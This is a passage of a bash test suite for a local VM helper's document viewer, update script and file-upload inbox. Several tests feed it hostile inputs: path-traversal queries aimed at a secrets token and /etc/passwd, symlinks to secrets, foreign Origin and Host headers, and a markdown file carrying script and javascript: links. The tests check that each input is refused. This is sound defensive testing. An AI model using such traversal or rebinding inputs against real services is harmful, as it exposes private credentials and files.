expect "docs: nothing left out" '^0 False 0$' <(dj "'%d %s %d' % (d['docs'][0]['filesLeftOut'], d['docs'][0]['cutShort'], d['docsCutOff'])")
expect "docs: an empty folder has no files" '^\[\]$' <(dj "d['docs'][1]['files']")
expect "docs: a missing folder says so" '^folder not found$' <(dj "d['docs'][2]['error']")
expect_not "docs: no secret, no file behind a link in the data" 'SECRET-TOKEN-VALUE|CANARY-ELSEWHERE|link-|hidden|\.dotdir|fifo|sock' "$DV/body"
dv GET /s/p@x/
expect "docs: the page carries them too" '"docs": \[\{"name": "docs1"' "$DV/body"

# docq <path, percent-encoded> [folder index]: doc.json for seat p
docq() { dv GET "/s/p@x/doc.json?doc=${2:-0}&path=$1"; }
docq notes.txt
expect "doc.json, a text file: 200, its text, bad bytes replaced" '^status=200$'
expect "doc.json, a text file: the text" '^True$' <(dj "d['text'] == 'plain text \\ufffd\\n'")
docq sub%2Finner%2Fdeep.md
expect "doc.json, a nested .md" '^True$' <(dj "'tree' in d or d.get('note') == 'the reading view could not show this file'")
docq bin.dat
expect "doc.json, a binary file: the note and the size, final" "^\\('not shown: a binary file', 3, True\\)$" <(dj "(d['note'], d['size'], d['final'])")
docq big.txt
expect "doc.json, over 64 KiB: the note and the size, final" "^\\('too large for the reading view \\(over 64 KiB\\)', 70001, True\\)$" <(dj "(d['note'], d['size'], d['final'])")
for case in ".hidden.md:a dot file" ".dotdir%2Fx.md:a file in a dot folder" "link-secret.md:a link to a secret" \
  "link-secrets-dir%2FTOKEN:a file through a linked folder" "link-out%2Fx.md:a file through a link out" \
  "link-in.md:a link inside the folder" "fifo.md:a FIFO" "sock:a socket" "..%2F..%2F.config%2Fomarig%2Fsecrets%2FTOKEN:a .. path" \
  "%2E%2E%2Fplain%2Fx:an encoded .." "%2Fetc%2Fpasswd:an absolute path" "nothere.md:an unlisted name" "README.md:99:a folder index past the list"; do
  name="${case%%:*}" rest="${case#*:}"
  if [ "${rest%%:*}" = 99 ]; then docq "$name" 99; label="${rest#*:}"; else docq "$name"; label="$rest"; fi
  expect "doc.json, $label: not found, the page may ask again" "^\\('not found in the folder any more; reload the page', False\\)$" <(dj "(d['note'], d['final'])")
  expect_not "doc.json, $label: nothing of it read" 'SECRET-TOKEN-VALUE|CANARY-ELSEWHERE|hidden' "$DV/body"
done
docq README.md 2
expect "doc.json, a missing folder: not found" '^not found in the folder any more; reload the page$' <(dj "d['note']")
for q in "doc=0" "path=README.md" "doc=0&path=README.md&doc=0" "doc=0&path=README.md&x=1" "doc=100&path=README.md" \
  "doc=a&path=README.md" "doc=0&path=%ff" "doc=0&path=a%00b" "doc=0&path=" "doc=0&path=$(printf 'a%.0s' $(seq 1 4097))"; do
  dv GET "/s/p@x/doc.json?$q"
  expect "doc.json, the query ${q:0:40}: 404" '^status=404$'
done
dv GET /s/p@x/doc.json?doc=0\&path=README.md 127.0.0.1:17434 http://evil.example
expect "doc.json, a foreign Origin: 403" '^status=403$'
dv GET /s/p@x/doc.json?doc=0\&path=README.md evil.example:17434
expect "doc.json, a foreign Host: 403" '^status=403$'
dv POST /s/p@x/doc.json?doc=0\&path=README.md
expect "doc.json, POST: refused" '^status=405$'
dv GET /s/nobody@x/doc.json?doc=0\&path=README.md
expect "doc.json, a seat without a pane: 404" '^status=404$'
if PATH="$WORK/bin:/usr/bin:/bin" python3 -I -c 'import markdown_it' 2>/dev/null; then
  docq README.md
  expect "doc.json, a .md: the reading view's tree" '^True$' <(dj "d['tree'][0]['t'] == 'h' and 'The result first.' in json.dumps(d['tree'])")
  docq evil.md
  expect "doc.json, a hostile .md: the script and javascript: only as text, no link" '^True True$' \
    <(dj "('<script>' in json.dumps(d['tree']), '\"href\"' not in json.dumps(d['tree']))" | tr -d '(),')
else
  echo "  skip  doc.json's .md cases: python3-markdown-it is not installed"
fi
expect "doc.json's notes don't speak of a repo" '^ok$' <(grep -E '^DIFF_DOC_[A-Z_]+ = ' "$REPO_ROOT/vm/omarig-vm" | grep -qi 'repo' || echo ok)
expect "md.json's notes are unchanged" '^2$' <(grep -cE '^DIFF_MD_(GONE = "not found in the repo any more; reload the page"|NOT_REGULAR = "not shown: not a regular file in the repo")$' "$REPO_ROOT/vm/omarig-vm")

# The functions themselves: a folder or a file swapped for a link after rigs.yaml was checked, the
# walk's limits.
# vmd <python with m, the helper as a module>: runs it
vmd() {
  HOME="$WORK/home" PATH="$WORK/bin:/usr/bin:/bin" python3 -I -c 'import importlib.machinery, importlib.util, sys
loader = importlib.machinery.SourceFileLoader("omarig_vm", sys.argv[1])
m = importlib.util.module_from_spec(importlib.util.spec_from_loader("omarig_vm", loader))
loader.exec_module(m)
exec(sys.argv[2])' "$WORK/opt/omarig-vm" "$@" 2>&1
}
ln -s "$SEC" "$WORK/home/work/swapped"
expect "walk: a folder that is a link now is not entered" '^\(None, 0, False, .not shown: not a folder, or reached through a symbolic link.\)$' \
  <(vmd "print(m.diff_doc_walk('$WORK/home/work/swapped'))")
expect "walk: nor a folder below a link" '^not shown: not a folder, or reached through a symbolic link$' \
  <(vmd "print(m.diff_doc_walk('$WORK/home/work/swapped/../swapped')[3])")
expect "doc.json's open: a listed file that became a link gives the note, not the secret" \
  "^\\{'note': 'not shown: not a regular file', 'final': True\\}$" \
  <(vmd "m.diff_manifest = lambda: ([], ['$DOC']); m.diff_doc_walk = lambda r: ([{'path': 'link-secret.md', 'size': 1, 'md': True}], 0, False, None); print(m.diff_doc_doc(0, 'link-secret.md'))")
expect "doc.json's open: a listed FIFO gives the note at once" \
  "^\\{'note': 'not shown: not a regular file', 'final': True\\}$" \
  <(vmd "m.diff_manifest = lambda: ([], ['$DOC']); m.diff_doc_walk = lambda r: ([{'path': 'fifo.md', 'size': 0, 'md': True}], 0, False, None); print(m.diff_doc_doc(0, 'fifo.md'))")
expect "doc.json's open: a listed file through a linked folder gives the note" \
  "^\\{'note': 'not shown: not a regular file', 'final': True\\}$" \
  <(vmd "m.diff_manifest = lambda: ([], ['$DOC']); m.diff_doc_walk = lambda r: ([{'path': 'link-secrets-dir/TOKEN', 'size': 1, 'md': False}], 0, False, None); print(m.diff_doc_doc(0, 'link-secrets-dir/TOKEN'))")
expect "doc.json's open: a file gone since the listing: not found, not final" \
  "^\\{'note': 'not found in the folder any more; reload the page', 'final': False\\}$" \
  <(vmd "m.diff_manifest = lambda: ([], ['$DOC']); m.diff_doc_walk = lambda r: ([{'path': 'gone.md', 'size': 1, 'md': True}], 0, False, None); print(m.diff_doc_doc(0, 'gone.md'))")
L="$WORK/limits"
mkdir -p "$L/many" "$L/links" "$L/deep" "$L/huge" "$L/closed"
(cd "$L/many" && seq 1 501 | xargs touch)
(cd "$L/huge" && seq 1 5100 | xargs touch)
chmod 000 "$L/closed"
(cd "$L/links" && for i in $(seq 1 5001); do ln -s /etc/passwd "l$i"; done; touch zz-after.md)
dd="$L/deep"; for i in $(seq 1 11); do dd="$dd/d$i"; mkdir -p "$dd"; touch "$dd/f$i.md"; done
expect "walk: 501 files: 500 listed, 1 left out" '^500 1 False$' <(vmd "f, l, s, e = m.diff_doc_walk('$L/many'); print(len(f), l, s)")
expect "walk: 5001 links: bounded, nothing listed, cut short" '^0 0 True$' <(vmd "f, l, s, e = m.diff_doc_walk('$L/links'); print(len(f), l, s)")
# Review S1: the walk reads no more of a folder than it may look at, not the whole folder.
expect "walk: 5100 files: os.scandir yields 5001 entries, not 5100; 500 listed, 4500 left out, cut short" '^500 4500 True 5001$' \
  <(vmd "import os
real, n = os.scandir, [0]
class Counted:
    def __init__(s, fd): s.it = real(fd)
    def __enter__(s): s.it.__enter__(); return s
    def __exit__(s, *a): return s.it.__exit__(*a)
    def __iter__(s):
        for e in s.it:
            n[0] += 1
            yield e
os.scandir = Counted
f, l, s, e = m.diff_doc_walk('$L/huge'); print(len(f), l, s, n[0])")
if [ "$(id -u)" != 0 ]; then
  expect "walk: a folder the agents' user may not read: its own note" "^\(None, 0, False, .not shown: the agents' user may not read this folder.\)\$" \
    <(vmd "print(m.diff_doc_walk('$L/closed'))")
fi
expect "walk: 11 folders deep: the files down to the 10th, not the 11th, cut short" '^10 True True False$' \
  <(vmd "f, l, s, e = m.diff_doc_walk('$L/deep'); p = [x['path'] for x in f]; print(len(f), s, 'd1/d2/d3/d4/d5/d6/d7/d8/d9/d10/f10.md' in p, any(x.endswith('f11.md') for x in p))")
chmod 700 "$L/closed"; rm -rf "$L"

echo "  document folders: every seat's page shows all of them, of every rig, each once; the 40"
team $'vm_shared_dirs:\n  - path: ~/work/docs1\n    access: read-write\n    docs: true\n  - path: ~/work/docs2\n    docs: true'
cat >>"$WORK/home/rigs/rigs.yaml" <<'YAML'
    seat_access:
      dev.impl: []
  - name: team-q
    spec: rigs/example-team/rig.yaml
    team_home: ~/tq
    repo_dirs: [specs, reviews]
    repos:
      - name: pq
YAML
mkdir -p "$WORK/home/tq/projects/pq/specs"
printf 'q@x\t%s\n' "$WORK/home/work/plain" >>"$DV/panes"
dv GET /s/p@x/diff.json
expect "two rigs: every rig's folders, each once, in manifest order" \
  "^\\['~/work/docs1', '~/work/docs2', '~/tq/projects/pq/specs', '~/tq/projects/pq/reviews'\\]$" <(dj "[f['path'] for f in d['docs']]")
cp "$DV/body" "$DV/p.json"
dv GET /s/q@x/diff.json
expect "two seats: the same folders on both pages" '^True$' \
  <(python3 -c 'import json, sys; a, b = (json.load(open(f))["docs"] for f in sys.argv[1:]); print(a == b)' "$DV/p.json" "$DV/body")
expect "a seat restricted away from every folder: still shown on the pages (the maintainer reads them)" '^4$' <(dj "len(d['docs'])")
echo '  - not a mapping' >>"$WORK/home/rigs/rigs.yaml"
dv GET /s/p@x/diff.json
expect "a rigs.yaml that no longer validates: no folders" '^\[\]$' <(dj "d['docs']")
expect "a rigs.yaml that no longer validates: the seat's own repos still shown" "^\\['r'\\]$" <(dj "[r['name'] for r in d['repos']]")
# A rig's own rig_shared_dirs with docs: true (OMARIG-109): listed with the others, once though two rigs list it.
team $'vm_shared_dirs:\n  - path: ~/work/docs1\n    docs: true'
cat >>"$WORK/home/rigs/rigs.yaml" <<'YAML'
    rig_shared_dirs:
      - path: ~/work/docs2
        docs: true
  - name: team-r
    spec: rigs/example-team/rig.yaml
    rig_shared_dirs:
      - path: ~/work/docs2
        docs: true
YAML
dv GET /s/p@x/diff.json
expect "rig_shared_dirs with docs: listed once, after the top-level ones" "^\\['~/work/docs1', '~/work/docs2'\\]$" <(dj "[f['path'] for f in d['docs']]")
# 38 own repos and 8 folders: 2 folders fit in the 40, 6 are cut off; 40 own repos: no folder.
Q="$WORK/home/work/q38"
for i in $(seq 1 38); do mkdir -p "$Q/r$i"; gitc "$Q/r$i" init -q -b main; done
team "vm_shared_dirs:
$(for i in $(seq 1 8); do printf '  - path: ~/work/dq%s\n    docs: true\n' "$i"; mkdir -p "$WORK/home/work/dq$i"; done)"
printf 'q38@x\t%s\n' "$Q" >>"$DV/panes"
dv GET /s/q38@x/diff.json
expect "38 repos and 8 folders: 2 folders shown, 6 cut off, in manifest order" "^\\(\\['dq1', 'dq2'\\], 6, 38\\)$" \
  <(dj "([f['name'] for f in d['docs']], d['docsCutOff'], len(d['repos']))")
for i in 39 40; do mkdir -p "$Q/r$i"; gitc "$Q/r$i" init -q -b main; done
dv GET /s/q38@x/diff.json
expect "40 repos and 8 folders: no folder, all 8 cut off" "^\\(\\[\\], 8\\)$" <(dj "(d['docs'], d['docsCutOff'])")
rm -rf "$WORK/home/rigs" "$Q" "$WORK/home/work/dq"* "$WORK/home/tq"
[ -d "$WORK/rigs.keep" ] && mv "$WORK/rigs.keep" "$WORK/home/rigs"
printf 'a@x\t%s\n' "$A" >"$DV/panes"

# An idle connection (a browser's preconnect, another process on the host) doesn't hold up the view.
check_idle() {
  python3 -c 'import http.client, socket, sys, time
port = int(sys.argv[1])
idle = socket.create_connection(("127.0.0.1", port))
start = time.time()
c = http.client.HTTPConnection("127.0.0.1", port, timeout=8)
c.request("GET", "/s/a@x/diff.json", headers={"Host": "127.0.0.1:17434"})
status = c.getresponse().status
print("status=%d in-time=%s" % (status, time.time() - start < 5))
idle.close()' "$DV_PORT" 2>&1
}
expect "an idle connection open: the next request still answers in time" '^status=200 in-time=True$' <(check_idle)
# A cross-site page's <img>/<script> sends no Origin, but Sec-Fetch-Site: only the page itself or the link pass.
# site_req <value>: GET diff.json with that Sec-Fetch-Site; prints the status
site_req() {
  python3 -c 'import http.client, sys
c = http.client.HTTPConnection("127.0.0.1", int(sys.argv[1]), timeout=60)
c.request("GET", "/s/a@x/diff.json", headers={"Host": "127.0.0.1:17434", "Sec-Fetch-Site": sys.argv[2]})
print("status=%d" % c.getresponse().status)' "$DV_PORT" "$1"
}
for v in cross-site same-site; do expect "Sec-Fetch-Site: $v: 403" '^status=403$' <(site_req "$v"); done
for v in same-origin none; do expect "Sec-Fetch-Site: $v: 200" '^status=200$' <(site_req "$v"); done
# Six requests at once: at most two diff builds run at the same time (git processes counted by a wrapper).
if command -v flock >/dev/null 2>&1; then
  stub git 'exec 9>"'"$DV"'/git.lock"
flock 9; n=$(( $(cat "'"$DV"'/git.now" 2>/dev/null || echo 0) + 1 )); echo "$n" >"'"$DV"'/git.now"
[ "$n" -le "$(cat "'"$DV"'/git.max" 2>/dev/null || echo 0)" ] || echo "$n" >"'"$DV"'/git.max"; flock -u 9
sleep 0.05; /usr/bin/git "$@"; rc=$?
flock 9; echo $(( $(cat "'"$DV"'/git.now") - 1 )) >"'"$DV"'/git.now"; flock -u 9
exit "$rc"'
  rm -f "$DV/git.now" "$DV/git.max"
  python3 -c 'import http.client, sys, threading
out = []
def get():
    c = http.client.HTTPConnection("127.0.0.1", int(sys.argv[1]), timeout=120)
    c.request("GET", "/s/a@x/diff.json", headers={"Host": "127.0.0.1:17434"})
    out.append(c.getresponse().status)
ts = [threading.Thread(target=get) for _ in range(6)]
[t.start() for t in ts]
[t.join() for t in ts]
print(" ".join(map(str, sorted(out))))' "$DV_PORT" >"$DV/par.out" 2>&1
  rm -f "$WORK/bin/git"
  expect "six requests at once: all answered" '^200 200 200 200 200 200$' "$DV/par.out"
  expect "six requests at once: at most two builds (git processes) at a time" '^[12]$' "$DV/git.max"
else
  echo "  skip  six requests at once: no flock(1)"
fi
# A client that resets its connection before the answer: no traceback in the log ("logs nothing" below).
python3 -c 'import socket, struct, sys
s = socket.create_connection(("127.0.0.1", int(sys.argv[1])))
s.sendall(b"GET /s/a@x/ HTTP/1.1\r\nHost: 127.0.0.1:17434\r\n\r\n")
s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
s.close()' "$DV_PORT"
sleep 2  # the server builds the page and writes to the reset connection

# Refused requests: a foreign Host or Origin (DNS rebinding, another site), unknown routes, bad seats.
dv GET /s/a@x/ rebind.example.invalid:17434
expect "a foreign Host: 403" '^status=403$'
expect_not "a foreign Host: none of the seat's data" 'small|r1|work/a' "$DV/body"
dv GET /s/a@x/diff.json 127.0.0.1:17435
expect "the right name on another port: 403" '^status=403$'
dv GET /s/a@x/diff.json -
expect "no Host: 403" '^status=403$'
dv GET /s/a@x/diff.json localhost:17434
expect "localhost with the port: 200" '^status=200$'
dv GET /s/a@x/diff.json 127.0.0.1:17434 http://example.invalid
expect "a foreign Origin: 403" '^status=403$'
dv GET /s/a@x/diff.json 127.0.0.1:17434 http://127.0.0.1:17434
expect "its own Origin: 200" '^status=200$'
for path in /s/gone@x/ '/s/x;id@y/' '/s/..%2F..@x/' /s/a@x/../../etc/passwd /s/a@x/other /etc/passwd /s/a@x '/s/a@x/diff.json?repo=r1' '/s/a@x/?whitespace=1'; do
  dv GET "$path"
  expect "$path: 404" '^status=404$'
done
printf 'a@x\t%s\na@x\t%s\n' "$A" "$B" >"$DV/panes"
dv GET /s/a@x/diff.json
expect "a seat with two panes: 404, not a guess" '^status=404$'
printf 'a@x\t%s\n' "$A" >"$DV/panes"
dv POST /s/a@x/diff.json
expect "POST: 405" '^status=405$'
dv HEAD /s/a@x/
expect "HEAD: 405" '^status=405$'
dv GET /diff2html.min.js
expect "the bundle: from the pinned folder" '/\* js \*/' "$DV/body"
expect "the bundle: JavaScript" '^Content-Type: text/javascript'
dv GET /app.js
expect "the page script: the one beside the helper" 'Diff2HtmlUI' "$DV/body"
expect_empty "the server logs nothing (no paths, no seats)" "$DV/server.log"
kill "$DV_PID" 2>/dev/null

# fetch-pinned: a download whose checksum isn't the pinned one installs nothing (AC6).
printf 'tampered\n' >"$DV/src.js"
h fetch-pinned "file://$DV/src.js" "$(printf '0%.0s' $(seq 1 64))" "$DV/out.js"
expect "fetch-pinned, wrong checksum: one line naming the fix" '^omarig-vm: out\.js: checksum [0-9a-f]{64} is not the pinned 0{64}; nothing installed\. Run omarig setup again; if it persists, turn the add-on off: omarig addon disable diff$'
expect "fetch-pinned, wrong checksum: exit 1" '^exit=1$'
check_absent "fetch-pinned, wrong checksum: no file" "$DV/out.js"
check_absent "fetch-pinned, wrong checksum: no partial file" "$DV/out.js.tmp"
h fetch-pinned "file://$DV/src.js" "$(sha256sum "$DV/src.js" | cut -d' ' -f1)" "$DV/out.js"
expect "fetch-pinned, the pinned checksum: exit 0" '^exit=0$'
expect "fetch-pinned, the pinned checksum: the file installed" '^tampered$' "$DV/out.js"
h fetch-pinned "file://$DV/src.js" not-a-sum "$DV/out2.js"
expect "fetch-pinned, a malformed checksum: the usage line" 'usage: omarig-vm fetch-pinned'
rm -f "$WORK/opt/vm.env" "$WORK/bin/tmux"

echo "Claude Code update (vm/update-claude.sh, stubbed claude)"
# The update step runs against a stub claude whose version is in $UC/version and whose
# `update` behaviour is in $UC/mode: bump (2.1.355), same, fail (exit 1, an error line), hang
# (sleeps past the time limit). Every `update` call is logged in $UC/calls.
UC="$WORK/uc"
mkdir -p "$UC/bin" "$UC/none"
cat >"$UC/bin/claude" <<'STUB'
#!/bin/sh
case "$1" in
  --version) printf '%s (Claude Code)\n' "$(cat "$UC_DIR/version")" ;;
  update)
    echo update >>"$UC_DIR/calls"
    case "$(cat "$UC_DIR/mode")" in
      bump) echo 2.1.355 >"$UC_DIR/version"; echo "Updated Claude Code to version 2.1.355" ;;
      same) echo "Claude Code is up to date (2.1.355)" ;;
      fail) echo "Checking for updates"; echo "Error: could not reach the update server" >&2; exit 1 ;;
      fail-ctl) printf 'Error: \033[31mdenied\033[0m \302\233 done\n' >&2; exit 1 ;;
      fail-long) echo "Error: $(printf '%0300d' 0 | tr 0 x)" >&2; exit 1 ;;
      hang) exec sleep 30 ;;
    esac ;;
esac
STUB
chmod +x "$UC/bin/claude"
# uc [VAR=value …]: run the step with the stub; output in $OUT (with exit=), calls in $UC/calls
uc() {
  : >"$UC/calls"
  env -u OMARIG_CMD -u OMARIG_NO_HINT -u UPDATE_CLAUDE_SECONDS UC_DIR="$UC" \
    PATH="$UC/bin:/usr/bin:/bin" UPDATE_CLAUDE_SECONDS=5 "$@" \
    bash "$REPO_ROOT/vm/update-claude.sh" >"$OUT" 2>&1
  echo "exit=$?" >>"$OUT"
  [ "$VERBOSE" = 1 ] && { echo "--- update-claude: $*"; cat "$OUT" "$UC/calls"; }
  return 0
}
echo 2.1.350 >"$UC/version"; echo bump >"$UC/mode"
uc
expect "changed: the result line" '^==> Claude Code 2\.1\.350 → 2\.1\.355$'
expect "changed: the hint says the running seats keep the old version" '^    Running seats keep using 2\.1\.350 until they restart\. This restarts them in their conversations once each team is quiet:$'
expect "changed: the restart command for every team" '^      omarig restart --all$'
expect "changed: exit 0" '^exit=0$'
expect "changed: the stub's update ran once" '^update$' "$UC/calls"
echo 2.1.350 >"$UC/version"; echo bump >"$UC/mode"
uc OMARIG_CMD='omarig --vm work'
expect "changed, a second VM: the hint names its command" '^      omarig --vm work restart --all$'
echo 2.1.355 >"$UC/version"; echo same >"$UC/mode"
uc
expect "unchanged: the line says so" '^==> Claude Code 2\.1\.355 \(unchanged\)$'
expect_not "unchanged: no restart hint" 'until they restart'
expect "unchanged: exit 0" '^exit=0$'
echo 2.1.350 >"$UC/version"; echo fail >"$UC/mode"
uc
expect "failed: the warning names the version that stays, and the reason from claude" '^==> Warning: could not update Claude Code \(it stays at 2\.1\.350\): Error: could not reach the update server$'
expect "failed: the fix" '^Run omarig setup again when the network is back\.$'
expect_not "failed: no result line, no restart hint" '→|rig down'
expect "failed: exit 0, setup goes on" '^exit=0$'
uc UPDATE_CLAUDE_STRICT=1 UPDATE_CLAUDE_RETRY=update-claude OMARIG_CMD='omarig --vm work'
expect "failed, strict (omarig update-claude): the warning first" '^==> Warning: could not update Claude Code \(it stays at 2\.1\.350\): Error: could not reach the update server$'
expect "failed, strict: the fix names update-claude" '^Run omarig --vm work update-claude again when the network is back\.$'
expect "failed, strict: exit 3" '^exit=3$'
echo same >"$UC/mode"
uc UPDATE_CLAUDE_STRICT=1
expect "unchanged, strict: exit 0" '^exit=0$'
echo bump >"$UC/mode"
uc UPDATE_CLAUDE_STRICT=1
expect "changed, strict: exit 0" '^exit=0$'
echo 2.1.350 >"$UC/version"; echo fail-ctl >"$UC/mode"
uc
expect "failed, control characters: the reason keeps its text, without ESC and the C1 byte" '^==> Warning: could not update Claude Code \(it stays at 2\.1\.350\): Error: \[31mdenied\[0m  done$'
# check_no_ctl <file>: succeeds when the file has no ESC and no C1 byte (UTF-8 C2 9B).
check_no_ctl() { ! LC_ALL=C grep -q "$(printf '\033')" "$1" && ! LC_ALL=C grep -q "$(printf '\302\233')" "$1"; }
if check_no_ctl "$OUT"; then PASS=$((PASS + 1)); echo "  ok    failed, control characters: no ESC and no C1 byte in the output"
else FAIL=$((FAIL + 1)); echo "  FAIL  failed, control characters: no ESC and no C1 byte in the output"; fi
echo 2.1.350 >"$UC/version"; echo fail-long >"$UC/mode"
uc
expect "failed, a long last line: the reason is cut to 200 characters" '^==> Warning: could not update Claude Code \(it stays at 2\.1\.350\): Error: x{193}$'
expect_not "failed, a long last line: no 201st character of the reason" 'x{194}'
# The temp log of the update is removed on exit, also after a failure.
mkdir -p "$WORK/tmpd"
echo 2.1.350 >"$UC/version"; echo fail >"$UC/mode"
env -u OMARIG_CMD TMPDIR="$WORK/tmpd" UC_DIR="$UC" PATH="$UC/bin:/usr/bin:/bin" UPDATE_CLAUDE_SECONDS=5 \
  bash "$REPO_ROOT/vm/update-claude.sh" >"$OUT" 2>&1
if [ -z "$(ls -A "$WORK/tmpd")" ]; then PASS=$((PASS + 1)); echo "  ok    failed: the temp log is removed on exit"
else FAIL=$((FAIL + 1)); echo "  FAIL  failed: the temp log is removed on exit"; fi
echo 2.1.350 >"$UC/version"; echo hang >"$UC/mode"
uc UPDATE_CLAUDE_SECONDS=1
expect "timeout: the warning says timed out, with the limit" '^==> Warning: could not update Claude Code \(it stays at 2\.1\.350\): timed out after 1 s$'
expect "timeout: exit 0" '^exit=0$'
echo 2.1.350 >"$UC/version"; echo bump >"$UC/mode"
# The PATH holds only what the script needs without claude (bash), never /usr/bin, where this
# computer may have a real claude (OMARIG-134, docs/dev/testing.md).
ln -sfn "$(command -v bash)" "$UC/none/bash"
if PATH="$UC/none" command -v claude >/dev/null 2>&1; then
  FAIL=$((FAIL + 1)); echo "  FAIL  no claude: a claude is reachable on the test's PATH; the case is not run"
else
  PASS=$((PASS + 1)); echo "  ok    no claude: no claude reachable on the test's PATH"
  env -u OMARIG_CMD -u OMARIG_NO_HINT UC_DIR="$UC" PATH="$UC/none" \
    bash "$REPO_ROOT/vm/update-claude.sh" >"$OUT" 2>&1; echo "exit=$?" >>"$OUT"
fi
expect "no claude: nothing printed" '^exit=0$'
# check_no_lines <file>: succeeds when the file has exactly one non-empty line.
check_no_lines() { [ "$(grep -c . "$1")" = 1 ]; }
if check_no_lines "$OUT"; then PASS=$((PASS + 1)); echo "  ok    no claude: no output line (only exit=)"
else FAIL=$((FAIL + 1)); echo "  FAIL  no claude: no output line (only exit=)"; fi
echo 2.1.350 >"$UC/version"; echo bump >"$UC/mode"
uc OMARIG_NO_HINT=1
expect "OMARIG_NO_HINT: the result line" '^==> Claude Code 2\.1\.350 → 2\.1\.355$'
expect_not "OMARIG_NO_HINT: no hint" 'until they restart|rig down'
echo garbage >"$UC/version"; echo same >"$UC/mode"
uc
expect "a version that is not x.y.z: the line says it is unknown" '^==> Claude Code \(version unknown\)$'
expect "a version that is not x.y.z: exit 0" '^exit=0$'
# A second run right after a change: nothing changes, the stub is called once for it.
echo 2.1.350 >"$UC/version"; echo bump >"$UC/mode"
uc
cp "$UC/version" "$UC/version.first"
uc
expect "second run: unchanged, the same line" '^==> Claude Code 2\.1\.355 \(unchanged\)$'
expect "second run: the stub's update called once in this run" '^update$' "$UC/calls"
if cmp -s "$UC/version" "$UC/version.first"; then PASS=$((PASS + 1)); echo "  ok    second run: the installed version is untouched"
else FAIL=$((FAIL + 1)); echo "  FAIL  second run: the installed version is untouched"; fi
# A wrong call: any argument is usage, status 2.
env -u OMARIG_CMD UC_DIR="$UC" PATH="$UC/bin:/usr/bin:/bin" bash "$REPO_ROOT/vm/update-claude.sh" now >"$OUT" 2>&1; echo "exit=$?" >>"$OUT"
expect "an argument: usage, exit 2" '^usage: update-claude\.sh \(takes no arguments\)$'
expect "an argument: exit 2" '^exit=2$'
expect "provision-user.sh runs the update script" '^bash "\$\{here\}/update-claude\.sh"$' <(grep -E '^bash ' "$REPO_ROOT/vm/provision-user.sh")
expect_not "provision-user.sh no longer prints the old 'present' line for Claude Code" 'Claude Code .*present' "$REPO_ROOT/vm/provision-user.sh"
expect "provision-user.sh exports the omarig command for the hint" '^export OMARIG_CMD=' "$REPO_ROOT/vm/provision-user.sh"

echo "omarig put: the file into the team's inbox (OMARIG-102, A44)"
# hput <name as printf %b> <content file> [size] [sha256] [team]: one put stream into the helper.
hput() {
  local hex size sum
  hex=$(printf '%b' "$1" | od -An -tx1 -v | tr -d ' \n')
  size=${3:-$(wc -c <"$2" | tr -d ' ')}
  sum=${4:-$(sha256sum "$2" | cut -d' ' -f1)}
  { printf 'put\t%s\t%s\t%s\t%s\n' "${5:-example-team}" "$hex" "$size" "$sum"; cat "$2"; } >"$WORK/put-in"
  h put <"$WORK/put-in"
}
IB="$WORK/home/work/inbox/example-team"
# inbox_ls: the inbox's entries, hidden ones too, one per line.
inbox_ls() { find "$IB" -mindepth 1 -maxdepth 1 -printf '%f\n' 2>/dev/null | LC_ALL=C sort; }
# hexof <text>: the text's bytes as lowercase hex.
hexof() { printf '%s' "$1" | od -An -tx1 -v | tr -d ' \n'; }
th_team
printf 'hello\n' >"$WORK/put.txt"
hput 'notes.md' "$WORK/put.txt"
expect "put: exit 0" '^exit=0$'
expect "put: one answer line of the exact shape" "^put	$RH/work/inbox/example-team	$(hexof notes.md)	$(sha256sum "$WORK/put.txt" | cut -d' ' -f1)$"
expect "put: the file stored, byte for byte" '^same$' <(cmp -s "$WORK/put.txt" "$IB/notes.md" && echo same)
expect "put: the inbox and its parent made, owner only" '^700 700$' <(stat -c %a "$WORK/home/work/inbox" "$IB" | paste -sd' ')
expect "put: the file 0600" '^600$' <(stat -c %a "$IB/notes.md")
expect "put: nothing else in the inbox" '^notes\.md$' <(inbox_ls | paste -sd' ')
hput 'notes.md' "$WORK/put.txt"
expect "put, the same name again: notes-2.md" "	$(hexof notes-2.md)	"
hput 'notes.md' "$WORK/put.txt"
expect "put, a third time: notes-3.md" '^notes-2\.md notes-3\.md notes\.md$' <(inbox_ls | paste -sd' ')
hput 'a.tar.gz' "$WORK/put.txt"; hput 'a.tar.gz' "$WORK/put.txt"
expect "put: a.tar.gz again is a.tar-2.gz" '^yes$' <([ -f "$IB/a.tar-2.gz" ] && echo yes)
hput 'x' "$WORK/put.txt"; hput 'x' "$WORK/put.txt"
expect "put: a name without a dot gets -2" '^yes$' <([ -f "$IB/x-2" ] && echo yes)
long=$(printf 'b%.0s' $(seq 1 251)).txt
hput "$long" "$WORK/put.txt"
expect "put: a 255-byte name stored unchanged" '^yes$' <([ -f "$IB/$long" ] && echo yes)
hput "$long" "$WORK/put.txt"
expect "put: its copy shortened to 255 bytes, still valid" '^255$' <(inbox_ls | grep -- '-2\.txt$' | grep '^bbbb' | tr -d '\n' | wc -c)
for n in 'with space.md' '-leading.md' 'Gr\0303\0274\0303\0237e.md'; do
  hput "$n" "$WORK/put.txt"
  expect "put: the name '$n' stored unchanged" '^yes$' <([ -f "$IB/$(printf '%b' "$n")" ] && echo yes)
done
rm -rf "$IB"; mkdir -p "$IB"
for n in "$(printf 'c%.0s' $(seq 1 256))" 'a/b' 'a\0000b' 'a\nb' 'a\0033b' 'a\0177b' 'a\0302\0205b' '.' '..' '.hidden' 'a\0377b'; do
  hput "$n" "$WORK/put.txt"
  expect "put: the name '${n:0:20}' refused" '^exit=(1|64)$'
  expect "put: the name '${n:0:20}': nothing stored" '^0$' <(inbox_ls | wc -l)
done
hput 'w.md' "$WORK/put.txt" 6 "$(printf '0%.0s' $(seq 1 64))"
expect "put, a wrong hash: refused" '^exit=6$'
expect "put, a wrong hash: one line, nothing stored" "nothing stored: the file's sha256 differs"
hput 'w.md' "$WORK/put.txt" 9
expect "put, a short stream: refused" '^exit=6$'
hput 'w.md' "$WORK/put.txt" 3
expect "put, a long stream: refused" '^exit=6$'
# A file that grew after the host hashed it: the first bytes match the header's hash, more follow.
hput 'grew.md' "$WORK/put.txt" 3 "$(head -c 3 "$WORK/put.txt" | sha256sum | cut -d' ' -f1)"
expect "put, longer than its header, the first bytes matching: refused" '^exit=6$'
expect "put, longer than its header: the reason" 'the stream is longer than its header says'
expect "put, longer than its header: nothing stored" '^no$' <([ -e "$IB/grew.md" ] && echo yes || echo no)
expect "put, wrong streams: nothing left, no .put- file" '^0$' <(inbox_ls | wc -l)
